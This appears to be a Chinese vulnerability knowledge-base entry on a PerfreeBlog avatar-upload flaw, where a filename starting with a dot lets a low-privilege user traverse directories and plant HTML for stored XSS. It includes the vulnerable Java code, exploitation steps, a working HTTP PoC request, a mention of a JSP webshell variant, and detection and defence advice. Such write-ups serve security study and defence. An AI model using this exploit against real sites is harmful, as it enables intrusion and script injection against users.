---
id: web-generic-file-upload-perfreeblog-uploadimg-firstdot-traversal-html-xss
title: PerfreeBlog /user/uploadImg 后缀取首个点后内容 + UUID 直拼：filename 以 . 开头注入 ../ 目录穿越，上传 HTML 致同源存储型 XSS
type: scenario
domain: web
path: web/generic/file-upload
technique: firstdot-suffix-uuid-concat-filename-traversal
tags:
- file-upload
- java
- spring
- spring-boot
- path-traversal
- stored-xss
- low-privilege
- perfreeblog
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1063
  verified_at: '2026-12-11T04:35:53+08:00'
  notes: 已对照原文与图01-03核对：filename ./a/../../../a.htm 经 indexOf 首点使整段路径作后缀、UUID直拼落盘穿越至 /avatar/a.htm，响应URL截图一致，访问弹窗1；USER角色即可调用，无后缀白名单。未验证JSP解析，affected_versions按原文省略（图07仅泄露测试部署版本3.1.2）。
url: /docs/web/generic/file-upload/web-generic-file-upload-perfreeblog-uploadimg-firstdot-traversal-html-xss/
draft: false
kb_aliases:
- PerfreeBlog 任意文件上传
- uploadImg 目录穿越
- indexOf 取后缀穿越
- 文件名可控上传 HTML
---

## 一句话结论

PerfreeBlog 的 `/user/uploadImg` 只要求任一注册角色，上传实现用 `multiFileName.substring(multiFileName.indexOf("."))` 取**第一个点**起的整段作为后缀、再以 `UUID + 后缀` 直接拼成落盘文件名；攻击者把 multipart filename 设为 `./a/../../../a.htm`，首个点（位置 0）使整段路径进入后缀，`/../` 让文件穿越出按日期的 avatar 目录落到 `/avatar/a.htm`，且文件名可控；上传带 `<script>` 的 HTML 后访问即同源存储型 XSS。

## 原理

- 入口 `@PostMapping("/user/uploadImg")`，`@RequiresRoles({ADMIN, EDITOR, CONTRIBUTE, USER}, OR)`——任一注册角色（含最低的 USER）即可调用。
- 上传工具方法：
  ```java
  String suffix = multiFileName.substring(multiFileName.indexOf("."));
  String filename = StringUtil.getUUID() + suffix;
  String dirPath = webUploadPath + "/avatar/" + yyyyMMdd + "/";
  File file = new File(dirPath + filename);
  multiFile.transferTo(file.getAbsoluteFile());
  ```
- 正常文件 `a.htm` 时 `indexOf(".")` 与 `lastIndexOf(".")` 相同，问题不显现；filename 以 `.` 开头（如 `./a/../../../a.htm`）时 `indexOf(".") == 0`，`substring(0)` 返回整段 `./a/../../../a.htm`，落盘路径变为 `<webUpload>/avatar/20250304/<UUID>./a/../../../a.htm`，路径归一化后文件写到 `<webUpload>/avatar/a.htm`——目录穿越 + 文件名（最后一段）可控。
- 没有后缀白名单/Content-Type/内容校验；`transferTo` 原样落字节，HTML 里的 `<script>` 在静态目录下被浏览器执行。
- 若目标容器解析 JSP 且上传目录可执行脚本，同样可上传 `.jsp`；文章实测的是 `.htm` + `<script>`。

## 触发条件

- 目标为 PerfreeBlog（`/admin/user/uploadImg`，Spring Boot + Tomcat）。
- 攻击者能注册任意角色账号（USER 即可）。
- 上传目录位于 Web 可访问路径（`/avatar/**` 静态可访问）。

## 利用步骤

1. 注册并登录普通账号，进入用户中心，抓取头像上传请求 `POST /admin/user/uploadImg`。
2. 将 multipart filename 改为 `./a/../../../a.htm`，Content-Type 设为 `image/jpeg`，内容为 `<script>alert(1)</script>`。
3. 响应 `data` 返回 `/avatar/20250304/<uuid>./a/../../../a.htm`（浏览器/服务器归一化后即 `/avatar/a.htm`）。
4. 访问 `http://target/avatar/a.htm`，脚本执行，验证同源存储型 XSS（可在管理员会话下造成更大危害）。

## PoC

```http
POST /admin/user/uploadImg HTTP/1.1
Host: 127.0.0.1:8080
Cookie: JSESSIONID=<普通用户会话>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarylMmLrnoJlJVVu0l0

------WebKitFormBoundarylMmLrnoJlJVVu0l0
Content-Disposition: form-data; name="file"; filename="./a/../../../a.htm"
Content-Type: image/jpeg

<script>alert(1)</script>
------WebKitFormBoundarylMmLrnoJlJVVu0l0--
```

```text
响应 {"code":200,"msg":"上传成功","data":"/avatar/20250304/e39cbb9e5021467aac269468a7c3bcc5./a/../../../a.htm"}
访问 /avatar/a.htm 弹窗 1。
```

## 变体与关联

- 调整 `../` 层数可写到 avatar 目录之外的其他 Web 目录；最后一段可命名为任意受控文件名。
- 目标解析 JSP 时可改传 `.jsp` webshell（文章未验证解析）。
- 关联：汇文 PictureUpload「首个点截取后缀 + 目录穿越」（机制相近但入口为 name 参数）；PB-CMS 保留原后缀上传 HTML 同源存储型 XSS（同为上传 HTML 的 XSS 结局）；NewBeeMall 随机名保留原后缀上传。

## 检测与防御

- 检测：multipart filename 以 `.` 开头或含 `../`；落盘路径出现 UUID 后接 `./`；`/avatar/**` 下出现 .htm/.html/.jsp 等非图片文件并被访问。
- 防御：后缀用 `lastIndexOf(".")` 提取并做白名单（仅 jpg/png/gif/webp）；服务端生成完整文件名，不拼接任何客户端路径段；对 filename 取 basename、拒绝路径分隔符；上传目录禁止脚本解析与 HTML 渲染（Content-Disposition: attachment、nosniff）。
